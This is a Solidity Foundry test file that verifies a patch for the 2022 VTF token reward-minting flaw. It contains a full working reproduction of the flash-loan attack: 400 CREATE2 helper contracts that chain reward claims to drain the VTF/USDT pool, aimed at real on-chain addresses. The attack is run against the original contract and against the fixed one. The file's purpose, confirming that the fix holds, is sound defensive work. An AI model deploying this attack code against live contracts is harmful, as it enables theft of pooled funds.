// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the VTF (Oct 2022) compounding mint.
//
// The fix (patch/fix.diff): updateUserBalance() restarts userBalanceTime[_user] on every
// call for a user that already has a timer, not only when it mints something. A timer
// started on an empty address is therefore restarted when VTF arrives (VTF._transfer calls
// updateUserBalance(to) before moving the balance), so a freshly received balance earns
// nothing for the time before it arrived. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/VTF.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-10-VTF_exp --match-path test/VTF_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IVTFLike is IERC20Like {
    function updateUserBalance(address _user) external;
    function getUserCanMint(address account) external view returns (uint256);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IDVMLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IVTFLike constant VTF = IVTFLike(0xc6548caF18e20F88cC437a52B6D388b0D54d830D);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IRouterLike constant ROUTER = IRouterLike(0x7529740ECa172707D8edBCcdD2Cba3d140ACBd85);
address constant DODO = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;
address constant PAIR = 0x825EF6A0f26A06367d6415fD34f9c9174fdF11e1;

/// The helper from test/VTF_exp.sol (unchanged).
contract ClaimReward {
    constructor() {
        VTF.updateUserBalance(address(this));
    }

    function claim(address receiver) external {
        VTF.updateUserBalance(address(this));
        VTF.transfer(receiver, VTF.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/VTF_exp.sol, moved into its own contract so it can run
/// against both versions: 400 CREATE2 helpers, then (after the warp) a 100,000 USDT DODO
/// flash loan, buy VTF, walk the helper chain, sell, repay.
contract VTFAttacker {
    address[] public contractList;

    function deployHelpers() external {
        bytes memory bytecode = type(ClaimReward).creationCode;
        for (uint256 salt = 0; salt < 400; salt++) {
            address a;
            assembly {
                a := create2(0, add(bytecode, 32), mload(bytecode), salt)
            }
            contractList.push(a);
        }
    }

    function run() external {
        IDVMLike(DODO).flashLoan(0, 100_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        _buyChainSell();
        USDT.transfer(DODO, 100_000 * 1e18);
    }

    // Measurements of the last _buyChainSell() (for the non-reverting variant below).
    uint256 public vtfBought;
    uint256 public vtfAfterChain;
    uint256 public usdtBack;

    /// The same buy -> helper chain -> sell with the attacker's own 100,000 USDT instead of a
    /// flash loan, so nothing reverts and the round trip can be measured.
    function runWithOwnFunds() external {
        _buyChainSell();
    }

    function _buyChainSell() internal {
        _swap(address(USDT), address(VTF), 100_000 * 1e18);
        vtfBought = VTF.balanceOf(address(this));
        VTF.transfer(contractList[0], VTF.balanceOf(address(this)));
        for (uint256 i = 0; i < contractList.length - 1; ++i) {
            (bool ok,) = contractList[i].call(abi.encodeWithSignature("claim(address)", contractList[i + 1]));
            require(ok);
        }
        (bool okLast,) =
            contractList[contractList.length - 1].call(abi.encodeWithSignature("claim(address)", address(this)));
        require(okLast);
        vtfAfterChain = VTF.balanceOf(address(this));
        _swap(address(VTF), address(USDT), VTF.balanceOf(address(this)));
        usdtBack = USDT.balanceOf(address(this));
    }

    function _swap(address from, address to, uint256 amount) internal {
        IERC20Like(from).approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract VTFPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc6548caf18e20f88cc437a52b6d388b0d54d830d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_535_101);
        vm.label(address(VTF), "VTF");
        vm.label(address(USDT), "USDT");
        vm.label(PAIR, "VTF/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(VTF), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same sequence as test/VTF_exp.sol: deploy the helpers (starting their timers), warp 2 days.
    function _prepareAttack() internal returns (VTFAttacker attacker) {
        attacker = new VTFAttacker();
        attacker.deployHelpers();
        vm.warp(block.timestamp + 2 days);
    }

    /// An ordinary buy: `to` swaps `usdtIn` USDT for VTF through the P2E router (buy fees apply).
    function _buy(address to, uint256 usdtIn) internal returns (uint256 received) {
        deal(address(USDT), to, usdtIn);
        vm.startPrank(to);
        USDT.approve(address(ROUTER), usdtIn);
        address[] memory path = new address[](2);
        path[0] = address(USDT);
        path[1] = address(VTF);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, to, block.timestamp);
        vm.stopPrank();
        received = VTF.balanceOf(to);
    }

    /// Control: the unpatched VTF is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        VTFAttacker attacker = _prepareAttack();
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        uint256 supplyBefore = VTF.totalSupply();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT lost", pairUsdtBefore - USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("vulnerable: VTF minted", VTF.totalSupply() - supplyBefore, 18);
        assertGt(profit, 58_000 * 1e18, "vulnerable VTF should be drained");
    }

    /// The patched contract: the helper chain mints nothing, the sale cannot repay the loan,
    /// the whole attack reverts and the pool keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        VTFAttacker attacker = _prepareAttack();
        uint256 pairUsdtBefore = USDT.balanceOf(PAIR);
        uint256 supplyBefore = VTF.totalSupply();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(PAIR), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(USDT.balanceOf(PAIR), pairUsdtBefore, "pool keeps its USDT");
        assertEq(VTF.totalSupply(), supplyBefore, "no VTF minted");
    }

    /// Patched, without the flash loan (attacker's own 100,000 USDT, nothing reverts): the
    /// 400-helper chain returns no more VTF than went in, and selling it back returns less USDT.
    function test_patched_helperChainMintsNothing() public {
        _applyPatch();
        VTFAttacker attacker = _prepareAttack();
        deal(address(USDT), address(attacker), 100_000 * 1e18);
        uint256 supplyBefore = VTF.totalSupply();
        attacker.runWithOwnFunds();
        emit log_named_decimal_uint("patched: VTF bought", attacker.vtfBought(), 18);
        emit log_named_decimal_uint("patched: VTF after the 400-helper chain", attacker.vtfAfterChain(), 18);
        emit log_named_decimal_uint("patched: USDT back from selling it", attacker.usdtBack(), 18);
        assertLe(attacker.vtfAfterChain(), attacker.vtfBought(), "the chain multiplies nothing");
        assertEq(VTF.totalSupply(), supplyBefore, "no VTF minted");
        assertLt(attacker.usdtBack(), 100_000 * 1e18, "the round trip loses money");
    }

    /// The root cause, isolated: an address whose timer was started while it was empty gets
    /// two days of reward on VTF it received a moment ago (control, original code).
    function test_vulnerable_freshBalanceEarnsPastTime() public {
        address fresh = makeAddr("fresh");
        VTF.updateUserBalance(fresh); // start the clock on an empty address
        vm.warp(block.timestamp + 2 days);
        uint256 shown = _buy(fresh, 1_000 * 1e18); // balanceOf = stored + pending reward
        uint256 pending = VTF.getUserCanMint(fresh);
        uint256 received = shown - pending;
        emit log_named_decimal_uint("vulnerable: VTF bought", received, 18);
        emit log_named_decimal_uint("vulnerable: reward claimable right after receipt", pending, 18);
        assertApproxEqRel(pending, received * 2 / 100, 1e15, "2 days of 1%/day on VTF held for 0 seconds");
    }

    /// Patched: the same address earns nothing for the time before its VTF arrived.
    function test_patched_freshBalanceEarnsNothing() public {
        _applyPatch();
        address fresh = makeAddr("fresh");
        VTF.updateUserBalance(fresh);
        vm.warp(block.timestamp + 2 days);
        uint256 stored = _buy(fresh, 1_000 * 1e18);
        emit log_named_decimal_uint("patched: VTF bought", stored, 18);
        assertGt(stored, 100 * 1e18, "above the 100 VTF accrual threshold");
        assertEq(VTF.getUserCanMint(fresh), 0, "no reward for time before the balance arrived");
        uint256 supplyBefore = VTF.totalSupply();
        VTF.updateUserBalance(fresh);
        assertEq(VTF.balanceOf(fresh), stored, "nothing minted");
        assertEq(VTF.totalSupply(), supplyBefore, "supply unchanged");
    }

    /// Patched: an honest holder still earns 1% per day on VTF it actually held, and transfers work.
    function test_patched_holderStillEarnsDailyReward() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 held = _buy(alice, 1_000 * 1e18);
        assertGt(held, 100 * 1e18, "above the 100 VTF accrual threshold");

        vm.warp(block.timestamp + 1 days);
        uint256 expected = (held / 100 / 86400) * 1 days;
        assertEq(VTF.getUserCanMint(alice), expected, "1% per day accrues");

        uint256 supplyBefore = VTF.totalSupply();
        VTF.updateUserBalance(alice);
        emit log_named_decimal_uint("patched: alice reward after 1 day", VTF.balanceOf(alice) - held, 18);
        assertEq(VTF.balanceOf(alice), held + expected, "reward minted to alice");
        assertEq(VTF.totalSupply(), supplyBefore + expected, "supply grows by the reward");
        assertEq(VTF.getUserCanMint(alice), 0, "clock restarted");

        // A wallet-to-wallet transfer is fee-free and still works.
        vm.prank(alice);
        VTF.transfer(bob, 50 * 1e18);
        assertEq(VTF.balanceOf(bob), 50 * 1e18, "bob received");
        assertEq(VTF.balanceOf(alice), held + expected - 50 * 1e18, "alice debited");
    }
}
